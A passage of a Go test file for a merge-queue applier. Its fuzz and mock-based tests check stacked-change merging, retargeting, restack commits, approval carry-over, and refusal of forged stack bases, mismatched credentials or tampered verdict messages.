// run is a prefix of its partition's queue, each member stacked on the one before as
// the provider declared; its green part is each member validated on the candidate
// beneath; one call pins every member beneath the top at its head, lowest first; and the
// bottom merges from its natural merge base, whatever it is stacked on, while each
// member above merges from its stack base.
func FuzzAtomicRun(f *testing.F) {
	f.Add([]byte{})
	f.Fuzz(atomicRunHolds)
}

// atomicRunHolds is FuzzAtomicRun's property over one input.
func atomicRunHolds(t *testing.T, data []byte) {
	d := &draw{data: data}
	atomic := d.n(2) == 1 // the provider merges stacks atomically
	n := 1 + d.n(6)       // changes in the partition
	q := make([]types.Change, n)
	for i := range q {
		c := change(fmt.Sprint(i + 1))
		switch {
		case i == 0 && d.n(2) == 1: // the bottom is stacked on a merged change
			c.StackBase = oid("merged head")
		case i > 0 && d.n(3) != 0: // stacked on the change before it
			c.Below, c.StackBase = q[i-1].ID, q[i-1].Head
			if d.n(4) != 0 { // and the provider says so
				c.Parent = q[i-1].ID
			}
		}
		q[i] = c
	}
	got := map[string]types.Verdict{}
	for i, c := range q {
		if d.n(4) == 0 { // no verdict yet
			continue
		}
		v := validated(c, base, "")
		if d.n(5) == 0 {
			v = types.Verdict{Change: c, Decision: types.DecisionKick, Code: types.CodeKickRed}
		}
		if i > 0 && d.n(4) != 0 { // validated on top of the change before it
			v.After = q[i-1].ID
			if d.n(4) != 0 { // onto its candidate
				v.Onto = got[q[i-1].ID].CandidateCommit
			}
		}
		got[c.ID] = v
	}

	run := stackRun(q, atomic)
	require.NotEmpty(t, run)
	require.Equal(t, q[:len(run)], run, "a run is a prefix of the queue")
	if !atomic {
		require.Len(t, run, 1)
	}
	for i := 1; i < len(run); i++ {
		require.Equal(t, run[i-1].ID, run[i].Below)
		require.Equal(t, run[i-1].ID, run[i].Parent)
	}
	if atomic && len(run) < n {
		next := q[len(run)]
		require.False(t, next.Below == run[len(run)-1].ID && next.Parent == run[len(run)-1].ID, "a run takes every declared member")
	}
	g := greenRun(run, got)
	for i := range run[:g] {
		want := validated(run[i], base, "")
		if i > 0 {
			want.After, want.Onto = run[i-1].ID, got[run[i-1].ID].CandidateCommit
		}
		require.Equal(t, want, got[run[i].ID])
	}
	if g < len(run) {
		v, ok := got[run[g].ID]
		require.False(t, ok && v.Decision == types.DecisionMerge && (g == 0 || v.After == run[g-1].ID && v.Onto == got[run[g-1].ID].CandidateCommit),
			"the green part takes every green member")
	}
	if g < 2 {
		return
	}
	green := run[:g]
	through := pins(green)
	require.Len(t, through, g-1, "every member beneath the top is pinned")
	for i, p := range through {
		require.Equal(t, types.PinnedChange{ID: green[i].ID, Commit: green[i].Head}, p)
	}
	bases := runBases(green)
	require.Empty(t, bases[0], "the bottom merges from its natural merge base")
	for i := 1; i < g; i++ {
		require.Equal(t, green[i].StackBase, bases[i])
	}
}

// FuzzRetarget holds retargeting to I18, retarget: the queue points a change at its
// base only when it targets the branch of the change it is stacked on and that change
// merged this run; anything else is a change retargeted after planning, and is skipped.
func FuzzRetarget(f *testing.F) {
	f.Add(true, "feature", "1", "feature", true)
	f.Add(true, "feature", "1", "release", true)
	f.Add(true, "", "1", "", true)
	f.Fuzz(func(t *testing.T, stacked bool, branch, belowID, target string, merged bool) {
		c := change("2")
		if stacked {
			c.Below = "1"
		}
		below := change(belowID)
		below.Branch = branch
		ok := retargetable(c, below, merged, target)
		want := stacked && belowID == "1" && merged && branch != "" && branch == target
		require.Equal(t, want, ok)
	})
}

// restacking answers c's merge up to the update commit it needs: c is stacked on m,
// merged as a squash, on a provider that keeps stacked branches linear, so the plain
// merge of c brings back what m's squash left out and c's own delta from m does not.
func (d doubles) restacking(c types.Change, m types.MergedChange, v types.Verdict) {
	d.provider.EXPECT().Describe(mock.Anything, applyQuery).
		Return(types.Capabilities{StackMerge: types.StackMergeSequential, LinearStacks: true, Methods: []types.MergeMethod{types.MethodSquash}, Committer: bot}, nil)
	d.bases(base)
	d.rechecks(c, approvedAs(c))
	// Its stack base is m's own commit, and the provider lists m merged onto the base.
	d.vcs.EXPECT().IsAncestor(mock.Anything, clone.Root, m.Head, c.Head).Return(true, nil).Once()
	d.lists(types.Changes{Base: "main", Changes: []types.Change{c}, Merged: []types.MergedChange{m}})
	d.vcs.EXPECT().RangeCommits(mock.Anything, clone.Root, base, m.Head, []string(nil)).Return([]magustypes.Commit{{ID: m.Head, Parents: []string{base}}}, nil).Once()
	d.vcs.EXPECT().FetchCommit(mock.Anything, clone.Root, clone.Remote, m.Commit).Return(nil).Once()
	d.vcs.EXPECT().IsAncestor(mock.Anything, clone.Root, m.Commit, base).Return(true, nil).Once()
	// The candidate is built with m recorded as merged into the base, so its natural
	// merge base is m's head.
	recorded := head("recorded")
	d.vcs.EXPECT().IsAncestor(mock.Anything, clone.Root, m.Head, base).Return(false, nil)
	d.vcs.EXPECT().FetchCommit(mock.Anything, clone.Root, clone.Remote, m.Head).Return(nil)
	d.vcs.EXPECT().TreeID(mock.Anything, clone.Root, base).Return("base tree", nil)
	d.vcs.EXPECT().CommitTree(mock.Anything, clone.Root, mock.MatchedBy(func(tc magustypes.TreeCommit) bool {
		return slices.Equal(tc.Parents, []string{base, m.Head})
	})).Return(recorded, nil)
	d.vcs.EXPECT().CreateCheckout(mock.Anything, clone.Root, mock.Anything, recorded, "").RunAndReturn(makeCheckout)
	d.vcs.EXPECT().StartMerge(mock.Anything, mock.Anything, c.Head, candidateIdentity).Return(nil)
	d.vcs.EXPECT().Conflicts(mock.Anything, mock.Anything).Return(nil, nil)
	d.vcs.EXPECT().Commit(mock.Anything, mock.Anything, magustypes.CheckoutCommit{CommitMeta: queueMeta("merge queue: candidate #"+c.ID, when)}).Return(v.CandidateCommit, nil)
	d.vcs.EXPECT().DiffTrees(mock.Anything, clone.Root, base, v.CandidateCommit).Return([]string{"lib/x.txt"}, nil)
	d.vcs.EXPECT().RemoveCheckout(mock.Anything, clone.Root, mock.Anything).Return(nil)
	d.vcs.EXPECT().TreeID(mock.Anything, clone.Root, v.CandidateCommit).Return("validated", nil)
	d.vcs.EXPECT().MergeTrees(mock.Anything, clone.Root, magustypes.TreeMerge{Ours: base, Theirs: c.Head}).Return(magustypes.TreeMergeResult{Tree: "plain"}, nil)
	d.vcs.EXPECT().DiffTrees(mock.Anything, clone.Root, "plain", "validated").Return([]string{"lib/x.txt"}, nil)
	d.facts.EXPECT().Classify(mock.Anything, []string{"lib/x.txt"}).Return(map[string]types.Writes{}, nil)
	d.vcs.EXPECT().MergeTrees(mock.Anything, clone.Root, magustypes.TreeMerge{Base: m.Head, Ours: base, Theirs: c.Head}).Return(magustypes.TreeMergeResult{Tree: "validated"}, nil)
	d.vcs.EXPECT().DiffTrees(mock.Anything, clone.Root, "validated", "validated").Return(nil, nil)
}

// A restack replaces the branch's commits with one holding their delta. That commit is
// the queue's: authored and committed by the committer, never passed off as the
// author's, and naming the head it replaces.
func TestARestackCommitIsTheQueuesAndNamesWhatItReplaces(t *testing.T) {
	m := types.MergedChange{ID: "9", Head: head("m9"), Commit: head("m9 on base"), Method: types.MethodSquash}
	c := change("1", "a")
	c.StackBase, c.Branch = m.Head, "feature"
	v := validated(c, base, "")
	plan := newPlan([]types.Change{c})
	plan.Merged = []types.MergedChange{m}

	d := newDoubles(t)
	d.restacking(c, m, v)
	update, after := head("restack"), oid("after")
	d.vcs.EXPECT().CommitTree(mock.Anything, clone.Root, magustypes.TreeCommit{
		CommitMeta: magustypes.CommitMeta{
			Message: fmt.Sprintf(`restack #1 onto main

Replaces %s and the commits beneath it that main lacks with one commit holding their delta onto %s.`, c.Head, base[:12]),
			Author: bot, Committer: bot,
		},
		Tree: "validated", Parents: []string{base}}).Return(update, nil)
	d.vcs.EXPECT().Push(mock.Anything, clone.Root, magustypes.PushLease{Remote: clone.Remote, Ref: "refs/heads/feature", To: update, Expected: c.Head}).Return(nil)
	d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, c.Head).Return(approvedAs(c), nil).Once()
	d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, c.Head).Return(types.Approval{Approved: true, Head: update, Base: "main", Method: c.Method, Queued: true}, nil).Once()
	d.bases(base, base, after)
	d.green(c, update)
	d.mergesAt(c, update, expectedSquash(v.Change), after, "validated", base)
	a := newApplier(t, d, plan, v)
	require.NoError(t, a.Run(t.Context(), plan))
}

// A restack would leave a change stacked on the replaced head carrying commits no queued
// change holds any more, so then only the author restacks.
func TestARestackThatWouldOrphanAChangeAboveIsKickedBack(t *testing.T) {
	m := types.MergedChange{ID: "9", Head: head("m9"), Commit: head("m9 on base"), Method: types.MethodSquash}
	c := change("1", "a")
	c.StackBase, c.Branch = m.Head, "feature"
	above := stacked("2", c, "a")
	v := validated(c, base, "")
	plan := newPlan([]types.Change{c, above})
	plan.Merged = []types.MergedChange{m}

	d := newDoubles(t)
	d.restacking(c, m, v)
	d.vcs.EXPECT().FetchCommit(mock.Anything, clone.Root, clone.Remote, above.Head).Return(nil)
	d.vcs.EXPECT().IsAncestor(mock.Anything, clone.Root, c.Head, above.Head).Return(true, nil)
	d.kicks(c, types.CodeKickRefused, "which would replace the commits #2 is stacked on")
	d.waits(above, above.Head, "not validated in this run")
	a := newApplier(t, d, plan, v)
	require.NoError(t, a.Run(t.Context(), plan))
}

// A change stacked on one that merged this run, still targeting that one's branch, is
// pointed at the base, approved again there, and merged.
func TestAStackedChangeTargetingTheBranchBeneathIsRetargetedOnceThatMergedAndMerges(t *testing.T) {
	one := change("1", "a")
	one.Branch = "feature-1"
	two := stacked("2", one, "a")
	v1 := validated(one, base, "")
	v2 := validated(two, v1.CandidateCommit, "1")
	cand1, cand2 := v1.CandidateCommit, v2.CandidateCommit
	after1, after2 := oid("after", "1"), oid("after", "2")
	plan := newPlan([]types.Change{one, two})

	d := newDoubles(t)
	d.caps()
	d.cleanMerge(v1, types.MergeResult{})
	d.bases(after1, after1, after1, after2)
	d.vcs.EXPECT().FetchCommit(mock.Anything, clone.Root, clone.Remote, two.Head).Return(nil)
	d.plain(two.Head)
	d.stackChecks(two)
	d.lists(types.Changes{Base: "main", Changes: []types.Change{one, two}})
	d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, two.Head).
		Return(types.Approval{Approved: true, Head: two.Head, Base: "feature-1", Method: types.MethodSquash, Queued: true}, nil).Once()
	retarget := d.provider.EXPECT().Retarget(mock.Anything, mock.MatchedBy(func(c types.Change) bool { return c.ID == "2" }), "main").Return(errors.New("lost retarget reply")).Once()
	d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, two.Head).Return(approvedAs(two), nil).Once().NotBefore(retarget)
	d.rebuilds(two, cand1, cand2, "a/y.go")
	d.vcs.EXPECT().IsAncestor(mock.Anything, clone.Root, one.Head, cand1).Return(true, nil)
	d.vcs.EXPECT().DiffTrees(mock.Anything, clone.Root, cand1, after1).Return(nil, nil)
	d.vcs.EXPECT().DiffTrees(mock.Anything, clone.Root, cand1, cand2).Return([]string{"a/y.go"}, nil).Once()
	d.vcs.EXPECT().MergeTrees(mock.Anything, clone.Root, magustypes.TreeMerge{Base: cand1, Ours: after1, Theirs: cand2}).Return(magustypes.TreeMergeResult{Tree: "tree 2"}, nil)
	d.vcs.EXPECT().MergeTrees(mock.Anything, clone.Root, magustypes.TreeMerge{Ours: after1, Theirs: two.Head}).Return(magustypes.TreeMergeResult{Tree: "tree 2"}, nil)
	d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, two.Head).Return(approvedAs(two), nil).Once()
	d.green(two, two.Head)
	d.mergesAt(two, two.Head, expectedSquash(v2.Change), after2, "tree 2", after1).NotBefore(retarget)
	a := newApplier(t, d, plan, v1, v2)
	require.NoError(t, a.Run(t.Context(), plan))
}

// A review of the commit beneath a merge of the base covers that merge only when the
// base's own regeneration, run on the plain merge, gives exactly the merge's tree.
func TestApplyProvesAReviewAcrossAMergeOfTheBaseByRegenerating(t *testing.T) {
	for name, tc := range map[string]struct {
		regenerated string
		merges      bool
	}{
		"the regeneration reproduces the merge": {regenerated: "merged tree", merges: true},
		"the merge holds something else":        {regenerated: "other tree"},
	} {
		t.Run(name, func(t *testing.T) {
			c := change("1", "a")
			v := validated(c, base, "")
			first, onBase := head("first"), head("on base")
			d := newDoubles(t)
			d.caps()
			d.vcs.EXPECT().FetchCommit(mock.Anything, clone.Root, clone.Remote, c.Head).Return(nil)
			// The head is a merge of the base into first that differs from their plain
			// merge in a declared output, so the review at first covers it once proven.
			d.vcs.EXPECT().FindCommit(mock.Anything, clone.Root, c.Head).Return(magustypes.Commit{ID: c.Head, Parents: []string{first, onBase}, Date: when}, nil)
			d.vcs.EXPECT().IsAncestor(mock.Anything, clone.Root, onBase, base).Return(true, nil)
			d.vcs.EXPECT().TreeID(mock.Anything, clone.Root, c.Head).Return("merged tree", nil)
			d.vcs.EXPECT().MergeTrees(mock.Anything, clone.Root, magustypes.TreeMerge{Ours: onBase, Theirs: first}).Return(magustypes.TreeMergeResult{Tree: "plain"}, nil)
			d.vcs.EXPECT().DiffTrees(mock.Anything, clone.Root, "plain", "merged tree").Return([]string{"gen/x.go"}, nil)
			d.facts.EXPECT().Classify(mock.Anything, []string{"gen/x.go"}).Return(map[string]types.Writes{"gen/x.go": {Output: true}}, nil)
			d.plain(first)
			d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, first).Return(approvedAs(c), nil)
			d.rebuilds(c, base, v.CandidateCommit, "a/x.go")
			// The proof: main's regeneration, proven to run none of the change's code, on
			// the plain merge.
			plain := head("plain merge")
			d.vcs.EXPECT().CommitTree(mock.Anything, clone.Root, magustypes.TreeCommit{CommitMeta: queueMeta("merge queue: plain merge of "+c.Head[:12], when),
				Tree: "plain", Parents: []string{first, onBase}}).Return(plain, nil)
			d.vcs.EXPECT().RangeFiles(mock.Anything, clone.Root, base, c.Head, []string(nil)).Return([]string{"a/x.go"}, nil)
			// The regeneration runs on the older base the merge brought in, whose
			// declarations the facts do not answer for, so its span to the base is proven.
			d.vcs.EXPECT().DiffTrees(mock.Anything, clone.Root, base, onBase).Return([]string{"docs/x.md"}, nil)
			d.vcs.EXPECT().DiffTrees(mock.Anything, clone.Root, onBase, plain).Return([]string{"a/x.go", "gen/x.go"}, nil)
			d.facts.EXPECT().Generation(mock.Anything, []string{"gen/x.go"}, []string{"a/x.go", "docs/x.md"}).Return(types.Generation{Units: []string{"gen"}}, nil)
			d.vcs.EXPECT().CreateCheckout(mock.Anything, clone.Root, mock.Anything, plain, "").RunAndReturn(makeCheckout)
			d.vcs.EXPECT().DirtyFiles(mock.Anything, mock.Anything, []string(nil)).Return([]string{"gen/x.go"}, nil)
			regenerated := head("regenerated")
			d.vcs.EXPECT().Commit(mock.Anything, mock.Anything, magustypes.CheckoutCommit{CommitMeta: queueMeta("regenerate generated files", when), Paths: []string{"gen/x.go"}}).Return(regenerated, nil)
			d.vcs.EXPECT().RemoveCheckout(mock.Anything, clone.Root, mock.Anything).Return(nil).Once()
			d.vcs.EXPECT().TreeID(mock.Anything, clone.Root, regenerated).Return(tc.regenerated, nil)
			if tc.merges {
				after := oid("after")
				d.bases(base, base, after)
				d.vcs.EXPECT().TreeID(mock.Anything, clone.Root, v.CandidateCommit).Return("validated", nil)
				d.vcs.EXPECT().MergeTrees(mock.Anything, clone.Root, magustypes.TreeMerge{Ours: base, Theirs: c.Head}).Return(magustypes.TreeMergeResult{Tree: "validated"}, nil)
				d.green(c, c.Head)
				d.mergesAt(c, c.Head, expectedSquash(v.Change), after, "validated", base)
			} else {
				d.bases(base)
				d.waits(c, c.Head, fmt.Sprintf("not approved at %s: `gen/x.go` are not what the base's regeneration makes of its plain merge", c.Head[:12]))
			}
			var ran []types.Regeneration
			a := newApplier(t, d, newPlan([]types.Change{c}), v)
			a.Regenerate = func(_ context.Context, r types.Regeneration) error {
				ran = append(ran, r)
				return nil
			}
			require.NoError(t, a.Run(t.Context(), newPlan([]types.Change{c})))
			require.Len(t, ran, 1)
			assert.Equal(t, []string{"gen/x.go"}, ran[0].Paths)
			assert.Equal(t, []string{"gen"}, ran[0].Units)
		})
	}
}

// Approval at an older commit carries over in apply as in planning, read against the
// plan's merged and unqueued changes: a rebase that changed nothing carries it, and an
// older commit carrying an unqueued change's head does not.
func TestApplyCarriesAnApprovalOverARebaseAgainstThePlansChanges(t *testing.T) {
	m := types.MergedChange{ID: "9", Head: head("m9"), Commit: head("m9 on base"), Method: types.MethodSquash}
	u := types.UnqueuedChange{ID: "7", Head: head("u7")}
	old, b0 := head("old"), head("old base")
	for name, tc := range map[string]struct {
		old     []magustypes.Commit
		carried bool
	}{
		"a rebase that changed nothing":      {old: []magustypes.Commit{{ID: old, Parents: []string{b0}}}, carried: true},
		"an older commit carrying #7's head": {old: []magustypes.Commit{{ID: old, Parents: []string{u.Head}}, {ID: u.Head, Parents: []string{b0}}}},
	} {
		t.Run(name, func(t *testing.T) {
			c := change("1", "a")
			v := validated(c, base, "")
			plan := newPlan([]types.Change{c})
			plan.Merged, plan.Unqueued = []types.MergedChange{m}, []types.UnqueuedChange{u}
			d := newDoubles(t)
			d.caps()
			d.vcs.EXPECT().FetchCommit(mock.Anything, clone.Root, clone.Remote, c.Head).Return(nil)
			d.plain(c.Head)
			d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, c.Head).
				Return(types.Approval{Head: c.Head, Base: "main", Method: types.MethodSquash, Queued: true, Reason: "stale", ApprovedCommit: old}, nil).Once()
			d.vcs.EXPECT().FetchCommit(mock.Anything, clone.Root, clone.Remote, old).Return(nil)
			d.vcs.EXPECT().RangeCommits(mock.Anything, clone.Root, base, old, []string(nil)).Return(tc.old, nil)
			// The merged change is read for its own commits; the unqueued one needs only its
			// head, and the change itself is the rebase being judged.
			d.vcs.EXPECT().FetchCommit(mock.Anything, clone.Root, clone.Remote, m.Head).Return(nil)
			d.vcs.EXPECT().RangeCommits(mock.Anything, clone.Root, base, m.Head, []string(nil)).Return([]magustypes.Commit{{ID: m.Head, Parents: []string{base}}}, nil)
			var out bytes.Buffer
			if tc.carried {
				after := oid("after")
				d.bases(base, base, after)
				d.vcs.EXPECT().RangeCommits(mock.Anything, clone.Root, base, c.Head, []string(nil)).Return([]magustypes.Commit{{ID: c.Head, Parents: []string{base}}}, nil).Once()
				d.vcs.EXPECT().MergeTrees(mock.Anything, clone.Root, magustypes.TreeMerge{Base: b0, Ours: base, Theirs: old}).Return(magustypes.TreeMergeResult{Tree: "rebased"}, nil)
				d.vcs.EXPECT().TreeID(mock.Anything, clone.Root, c.Head).Return("rebased", nil)
				d.rebuilds(c, base, v.CandidateCommit, "a/x.go")
				d.vcs.EXPECT().TreeID(mock.Anything, clone.Root, v.CandidateCommit).Return("validated", nil)
				d.vcs.EXPECT().MergeTrees(mock.Anything, clone.Root, magustypes.TreeMerge{Ours: base, Theirs: c.Head}).Return(magustypes.TreeMergeResult{Tree: "validated"}, nil)
				d.provider.EXPECT().ApprovalAt(mock.Anything, mock.Anything, old).Return(approvedAs(c), nil).Once()
				d.green(c, c.Head)
				d.mergesAt(c, c.Head, expectedSquash(v.Change), after, "validated", base)
			} else {
				d.bases(base)
				d.waits(c, c.Head, fmt.Sprintf("approval at %s was withdrawn: stale", c.Head[:12]))
			}
			a := newApplier(t, d, plan, v)
			a.Events = NewEvents(&out)
			require.NoError(t, a.Run(t.Context(), plan))
			assert.Equal(t, tc.carried, strings.Contains(out.String(), "rebased with its diff unchanged, so its approval carried over"))
		})
	}
}

// A base requiring the queue's status from an integration other than the credential's
// counts none of the statuses apply would post, so apply refuses before it writes
// anything: no stale success is reset, no status posted.
func TestApplyRefusesAStatusPinnedToAnotherIntegration(t *testing.T) {
	for name, tc := range map[string]struct {
		app        string
		credential types.Integration
		pinned     string
	}{
		"pinned to GitHub Actions, holding the queue app's": {app: "acme-queue", credential: types.Integration{ID: "812", Name: "acme queue"}, pinned: "15368"},
		"pinned to another app, holding the queue app's":    {app: "acme-queue", credential: types.Integration{ID: "812", Name: "acme queue"}, pinned: "977"},
	} {
		t.Run(name, func(t *testing.T) {
			d := newDoubles(t)
			setup := &types.Setup{StatusContext: DefaultStatusContext, Credential: tc.credential,
				RequiredChecks: []types.RequiredCheck{{Context: "ci gate"}, {Context: DefaultStatusContext, Integration: tc.pinned}}}
			d.provider.EXPECT().Describe(mock.Anything, types.ListQuery{Base: "main", StatusContext: DefaultStatusContext, App: tc.app}).
				Return(types.Capabilities{StackMerge: types.StackMergeSequential, Methods: []types.MergeMethod{types.MethodSquash}, Setup: setup}, nil)
			a, err := NewApplier(d.vcs, clone, d.provider, d.src, d.facts, t.TempDir())
			require.NoError(t, err)
			a.Base, a.App = "main", tc.app
			err = a.Run(t.Context(), newPlan([]types.Change{change("1", "a")}))
			var diag *magustypes.DiagnosticError
			require.ErrorAs(t, err, &diag)
			assert.Equal(t, magustypes.QueueCredentialMismatch, diag.Code)
			assert.ErrorContains(t, err, fmt.Sprintf("main requires status \"merge-queue\" from integration %s, and the queue's credential posts it as %s", tc.pinned, tc.credential.String()))
		})
	}
}

func TestCheckCredentialPassesWhatTheProviderCounts(t *testing.T) {
	app := types.Integration{ID: "812"}
	for name, s := range map[string]*types.Setup{
		"no setup reported": nil,
		"pinned to the credential": {StatusContext: "merge-queue", Credential: app,
			RequiredChecks: []types.RequiredCheck{{Context: "merge-queue", Integration: "812"}}},
		"required from anyone": {StatusContext: "merge-queue", Credential: app,
			RequiredChecks: []types.RequiredCheck{{Context: "merge-queue"}}},
		"not required": {StatusContext: "merge-queue", Credential: app},
		"another context pinned elsewhere": {StatusContext: "merge-queue", Credential: app,
			RequiredChecks: []types.RequiredCheck{{Context: "deploy", Integration: "977"}}},
	} {
		t.Run(name, func(t *testing.T) {
			require.NoError(t, checkCredential(s, "main"))
		})
	}
}

// requireUnverified asserts err is applying stopping on a plan it could not verify.
func requireUnverified(t *testing.T, err error, want string) {
	t.Helper()
	var diag *magustypes.DiagnosticError
	require.ErrorAs(t, err, &diag)
	assert.Equal(t, magustypes.QueuePlanUnverified, diag.Code)
	assert.ErrorContains(t, err, want)
}

// The base and the remote are apply's own. A plan naming others is refused before the
// provider is asked anything, so nothing is posted, reset or merged.
func TestApplyRefusesAPlanForAnotherBaseOrRemote(t *testing.T) {
	c := change("1", "a")
	for name, tc := range map[string]struct {
		base, remote string
		want         string
	}{
		"another base":   {base: "release", want: `the plan merges into "main", and this applier merges into "release"`},
		"another remote": {base: "main", remote: "https://github.com/acme/widgets", want: `the plan names remote "", and this applier's remote is "https://github.com/acme/widgets"`},
	} {
		t.Run(name, func(t *testing.T) {
			d := newDoubles(t)
			a, err := NewApplier(d.vcs, clone, d.provider, d.src, d.facts, t.TempDir())
			require.NoError(t, err)
			a.Base, a.RemoteURL = tc.base, tc.remote
			requireUnverified(t, a.Run(t.Context(), newPlan([]types.Change{c})), tc.want)
		})
	}
	d := newDoubles(t)
	a, err := NewApplier(d.vcs, clone, d.provider, d.src, d.facts, t.TempDir())
	require.NoError(t, err)
	require.EqualError(t, a.Run(t.Context(), newPlan([]types.Change{c})), "applier needs the base branch it merges into")
}

// Every candidate was built on the plan's base commit; a base that does not carry it is
// not the base the plan was made for, and nothing merges onto it.
func TestApplyRefusesABaseThatDoesNotCarryThePlansBaseCommit(t *testing.T) {
	d := newDoubles(t)
	c := change("1", "a")
	rewritten := head("rewritten")
	d.caps()
	d.bases(rewritten)
	d.vcs.EXPECT().IsAncestor(mock.Anything, clone.Root, base, rewritten).Return(false, nil).Once()
	a := newApplier(t, d, newPlan([]types.Change{c}), validated(c, base, ""))
	requireUnverified(t, a.Run(t.Context(), newPlan([]types.Change{c})), fmt.Sprintf("the plan's base commit %s is not on main at %s", base[:12], rewritten[:12]))
}

// A stack base is where the delta a change's reviewers approved starts. Merging from any
// other commit merges a delta nobody reviewed: one carrying the base's tree would give
// the head's own tree, reverting everything the base gained since. So a stack base must
// be beneath the head, off the base, and the reviewed head of the change beneath.
func TestApplyRefusesAStackBaseThatIsNotTheReviewedHeadBeneath(t *testing.T) {
	forged := head("main's tree")
	for name, tc := range map[string]struct {
		answer func(d doubles, two types.Change)
		want   string
	}{
		"not beneath its head": {func(d doubles, two types.Change) {
			d.vcs.EXPECT().IsAncestor(mock.Anything, clone.Root, forged, two.Head).Return(false, nil).Once()
		}, fmt.Sprintf("stack base %s is not beneath its head %s", forged[:12], head("2")[:12])},
		"on the base": {func(d doubles, two types.Change) {
			d.vcs.EXPECT().IsAncestor(mock.Anything, clone.Root, forged, two.Head).Return(true, nil).Once()
			d.vcs.EXPECT().IsAncestor(mock.Anything, clone.Root, forged, base).Return(true, nil).Once()
		}, fmt.Sprintf("stack base %s is already on main", forged[:12])},
		"not the head of the change beneath": {func(d doubles, two types.Change) {
			d.vcs.EXPECT().IsAncestor(mock.Anything, clone.Root, forged, two.Head).Return(true, nil).Once()
			d.vcs.EXPECT().IsAncestor(mock.Anything, clone.Root, forged, base).Return(false, nil).Once()
			d.lists(types.Changes{Base: "main", Changes: []types.Change{two}})
		}, fmt.Sprintf("stack base %s is not %s, the head #1 was reviewed at", forged[:12], head("1")[:12])},
	} {
		t.Run(name, func(t *testing.T) {
			d := newDoubles(t)
			one := change("1", "a")
			two := stacked("2", one, "a")
			two.StackBase = forged
			v1, v2 := validated(one, base, ""), validated(two, candidateID(base, one.Head), "1")
			plan := newPlan([]types.Change{one, two})
			d.caps()
			d.cleanMerge(v1, types.MergeResult{})
			after := oid("after", "1")
			d.bases(after)
			d.vcs.EXPECT().FetchCommit(mock.Anything, clone.Root, clone.Remote, two.Head).Return(nil).Once()
			tc.answer(d, two)
			a := newApplier(t, d, plan, v1, v2)
			requireUnverified(t, a.Run(t.Context(), plan), "the plan's stack of #2: "+tc.want)
		})
	}
}

// A change stacked on one that merged is measured from that change's own commit, which
// the provider must list as merged onto the base; any other commit is refused.
func TestApplyRefusesAStackBaseNoMergedChangeHolds(t *testing.T) {
	d := newDoubles(t)
	m := types.MergedChange{ID: "9", Head: head("m9"), Commit: head("m9 on base"), Method: types.MethodSquash}
	c := change("1", "a")
	c.StackBase = head("forged")
	d.caps()
	d.bases(base)
	d.vcs.EXPECT().FetchCommit(mock.Anything, clone.Root, clone.Remote, c.Head).Return(nil).Once()
	d.vcs.EXPECT().IsAncestor(mock.Anything, clone.Root, c.StackBase, c.Head).Return(true, nil).Once()
	d.vcs.EXPECT().IsAncestor(mock.Anything, clone.Root, c.StackBase, base).Return(false, nil).Once()
	d.lists(types.Changes{Base: "main", Changes: []types.Change{c}, Merged: []types.MergedChange{m}})
	d.vcs.EXPECT().FetchCommit(mock.Anything, clone.Root, clone.Remote, m.Head).Return(nil).Once()
	d.vcs.EXPECT().RangeCommits(mock.Anything, clone.Root, base, m.Head, []string(nil)).Return([]magustypes.Commit{{ID: m.Head, Parents: []string{base}}}, nil).Once()
	plan := newPlan([]types.Change{c})
	a := newApplier(t, d, plan, validated(c, base, ""))
	requireUnverified(t, a.Run(t.Context(), plan), fmt.Sprintf("stack base %s is neither the head of a change beneath it nor a commit of one the provider lists as merged", c.StackBase[:12]))
}

// A stack the provider now declares differently than the plan's may have changed after
// planning, so the change waits rather than stopping the run.
func TestAStackTheProviderNowDeclaresDifferentlyWaits(t *testing.T) {
	d := newDoubles(t)
	one := change("1", "a")
	two := stacked("2", one, "a")
	v1, v2 := validated(one, base, ""), validated(two, candidateID(base, one.Head), "1")
	plan := newPlan([]types.Change{one, two})
	d.caps()
	d.cleanMerge(v1, types.MergeResult{})
	after := oid("after", "1")
	d.bases(after)
	d.vcs.EXPECT().FetchCommit(mock.Anything, clone.Root, clone.Remote, two.Head).Return(nil).Once()
	d.stackChecks(two)
	moved := two
	moved.Parent = "5"
	d.lists(types.Changes{Base: "main", Changes: []types.Change{moved}})
	d.waits(two, two.Head, "the provider now says it is stacked on #5, not #1")
	a := newApplier(t, d, plan, v1, v2)
	require.NoError(t, a.Run(t.Context(), plan))
}

// The squash message is applying's own, from the change's commits: a validation job runs
// the change's code, so a message it wrote is the author's, and a verdict carrying one
// has it ignored.
func TestTheSquashMessageIsApplyingsOwnWhateverTheVerdictCarries(t *testing.T) {
	d := newDoubles(t)
	c := change("1", "a")
	var doc bytes.Buffer
	require.NoError(t, writeVerdict(&doc, validated(c, base, "")))
	forged := bytes.Replace(doc.Bytes(), []byte("{"), []byte(`{"message": "* revert main",`), 1)
	v, err := readVerdict(bytes.NewReader(forged))
	require.NoError(t, err)
	d.caps()
	d.cleanMerge(v, types.MergeResult{})
	a := newApplier(t, d, newPlan([]types.Change{c}), v)
	require.NoError(t, a.Run(t.Context(), newPlan([]types.Change{c})))
}
